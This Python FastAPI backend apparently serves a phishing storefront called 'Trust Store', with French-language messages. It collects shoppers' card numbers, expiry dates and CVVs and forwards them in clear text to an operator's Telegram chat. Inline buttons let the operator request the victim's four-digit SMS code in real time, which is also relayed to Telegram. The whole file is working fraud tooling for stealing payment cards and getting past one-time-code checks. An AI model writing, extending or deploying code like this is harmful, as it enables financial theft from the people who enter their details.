import os
import uuid
import httpx
from fastapi import FastAPI, Request, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from pydantic import BaseModel

BOT_TOKEN = os.environ["BOT_TOKEN"]
CHAT_ID   = os.environ["CHAT_ID"]
API       = f"https://api.telegram.org/bot{BOT_TOKEN}"

app = FastAPI()

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=False,
    allow_methods=["*"],
    allow_headers=["*"],
)

@app.middleware("http")
async def catch_errors(request: Request, call_next):
    try:
        return await call_next(request)
    except Exception as e:
        return JSONResponse(
            status_code=500,
            content={"detail": str(e)},
            headers={"Access-Control-Allow-Origin": "*"},
        )

PENDING: dict[str, dict] = {}

class Order(BaseModel):
    lastName: str = ""
    firstName: str = ""
    email: str = ""
    phone: str = ""
    address: str = ""
    postal: str = ""
    city: str = ""
    cardNumber: str
    expiry: str
    cvv: str
    qty: int = 1

async def tg(method: str, payload: dict):
    async with httpx.AsyncClient(timeout=10) as c:
        r = await c.post(f"{API}/{method}", json=payload)
    return r.json()

@app.get("/health")
async def health():
    return {"ok": True}

@app.post("/api/order")
async def order(o: Order):
    order_id = uuid.uuid4().hex[:8]
    PENDING[order_id] = {"status": "pending", "code": None, "data": o.model_dump()}

    card_digits = "".join(c for c in o.cardNumber if c.isdigit())
    card_fmt = " ".join(card_digits[i:i+4] for i in range(0, len(card_digits), 4))

    text = (
        "🛒 *NOUVELLE COMMANDE — Trust Store*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "💳 *Informations bancaires*\n"
        f"🔢 *Carte* : `{card_fmt}`\n"
        f"📅 *Expiration* : `{o.expiry}`\n"
        f"🔐 *CVV* : `{o.cvv}`\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 *Réf* : `{order_id}`\n"
        f"📦 *Quantité* : {o.qty}"
    )

    await tg("sendMessage", {
        "chat_id": CHAT_ID,
        "text": text,
        "parse_mode": "Markdown",
        "reply_markup": {
            "inline_keyboard": [[
                {"text": "🔢 Code 4 Chiffres", "callback_data": f"code:{order_id}"},
                {"text": "❌ Refuser", "callback_data": f"refuse:{order_id}"},
            ]]
        }
    })
    return {"ok": True, "order_id": order_id}

@app.get("/api/status/{order_id}")
async def status(order_id: str):
    if order_id not in PENDING:
        return {"status": "unknown"}
    return {"status": PENDING[order_id]["status"]}

@app.post("/api/code")
async def submit_code(payload: dict):
    order_id = payload.get("order_id")
    code = payload.get("code", "")
    if order_id not in PENDING:
        raise HTTPException(404, "order inconnue")
    if not (code.isdigit() and len(code) == 4):
        raise HTTPException(400, "code invalide")
    PENDING[order_id]["status"] = "code_sent"
    PENDING[order_id]["code"] = code
    await tg("sendMessage", {
        "chat_id": CHAT_ID,
        "text": (
            "🔑 *CODE SMS REÇU*\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"🆔 *Réf* : `{order_id}`\n"
            f"🔢 *Code* : `{code}`"
        ),
        "parse_mode": "Markdown",
    })
    return {"ok": True}

@app.post("/api/telegram/webhook")
async def webhook(request: Request):
    data = await request.json()
    cb = data.get("callback_query")
    if not cb:
        return {"ok": True}

    cb_id = cb["id"]
    action, _, order_id = cb.get("data", "").partition(":")

    if order_id not in PENDING:
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Commande expirée."})
        return {"ok": True}

    if action == "refuse":
        PENDING[order_id]["status"] = "refused"
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Commande refusée."})
        await tg("editMessageReplyMarkup", {
            "chat_id": CHAT_ID,
            "message_id": cb["message"]["message_id"],
            "reply_markup": {"inline_keyboard": [[
                {"text": "❌ Refusée", "callback_data": "noop"}
            ]]}
        })
    elif action == "code":
        PENDING[order_id]["status"] = "waiting_code"
        await tg("answerCallbackQuery", {"callback_query_id": cb_id, "text": "Demande de code envoyée."})
        await tg("editMessageReplyMarkup", {
            "chat_id": CHAT_ID,
            "message_id": cb["message"]["message_id"],
            "reply_markup": {"inline_keyboard": [[
                {"text": "🔢 Code demandé", "callback_data": "noop"}
            ]]}
        })
    return {"ok": True}
